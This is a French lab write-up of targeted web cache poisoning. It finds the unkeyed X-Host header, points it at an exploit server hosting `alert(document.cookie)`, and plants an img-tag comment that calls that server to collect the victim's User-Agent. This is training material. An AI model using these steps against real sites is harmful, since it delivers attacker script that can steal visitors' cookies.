---
icon: face-woozy
---

# Empoisonnement de cache ciblé via un header inconnu

### Targeted web cache poisoning using an unknown header

Empoisonner le cache avec une réponse qui exécute `alert(document.cookie)` dans le navigateur d’un visiteur, **mais uniquement pour un sous-ensemble d’utilisateurs** correspondant à la victime.

#### Observation initiale

* On intercepte la requête/réponse.

<figure><img src="../../.gitbook/assets/{796A221C-7A49-4DED-ABF1-B535279255B9}.png" alt=""><figcaption></figcaption></figure>

Avec l’extension **Param Miner**, on lance la détection des en-têtes exploitables

<figure><img src="../../.gitbook/assets/{DCB734EE-B795-48BF-ABDD-93D7A1CD52E9}.png" alt=""><figcaption></figcaption></figure>

* L’outil révèle un **header “secret”** : `X-Host`.

<figure><img src="../../.gitbook/assets/{D8BCAADE-DDBE-48EE-A7EB-BA812DC6BD12}.png" alt=""><figcaption></figcaption></figure>

Si on envoie `X-Host: test.com`, la valeur se retrouve réinjectée dans la réponse (dans un `src`).

```http
X-Host: test.com
```

#### Mise en place de la charge utile

1. Sur l’**Exploit Server**, on crée une ressource **avec comme chemin/titre** :
   * `/resources/js/tracking.js`

<figure><img src="../../.gitbook/assets/{411AFDCB-B42C-4972-B068-D7461D9E1A1E}.png" alt=""><figcaption></figcaption></figure>

Contenu du fichier :

```javascript
alert(document.cookie)
```

<figure><img src="../../.gitbook/assets/{FDD754D4-AA57-4933-8D7B-9D7635E6D4D4}.png" alt=""><figcaption></figcaption></figure>

#### Empoisonnement du cache (ciblage via X-Host)

* On renvoie la requête avec :

```http
X-Host: exploit-0ae9007b03acd9a1802ccfa901070019.exploit-server.net
```

<figure><img src="../../.gitbook/assets/{A7E4C6DA-A199-42FA-8D14-48CA40B0F641}.png" alt=""><figcaption></figcaption></figure>

La page charge alors le `tracking.js` depuis l’exploit server, ce qui déclenche l’alerte.

<figure><img src="../../.gitbook/assets/{0B1758E4-1C9B-4776-AAF9-3FA9536B3E75}.png" alt=""><figcaption></figcaption></figure>

#### Ciblage de la victime avec le User-Agent

* On remarque que la réponse varie selon `User-Agent` (via `Vary`), donc pour toucher la victime il faut **connaître son UA**.

<figure><img src="../../.gitbook/assets/{E82E8BD5-9468-4135-B5EA-408993403F6C}.png" alt=""><figcaption></figcaption></figure>

On poste un commentaire qui force un chargement vers l’exploit server :

```http
<img src="https://exploit-0ae9007b03acd9a1802ccfa901070019.exploit-server.net/">
```

<figure><img src="../../.gitbook/assets/{5D53AD8C-ED0E-46C5-967F-2CB20D800A65}.png" alt=""><figcaption></figcaption></figure>

Dans les logs de l’exploit server, on récupère le User-Agent de la victime :

<figure><img src="../../.gitbook/assets/{B08A4A37-EF7A-4998-8BE6-B981F7FA5DE3}.png" alt=""><figcaption></figcaption></figure>

`Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36`
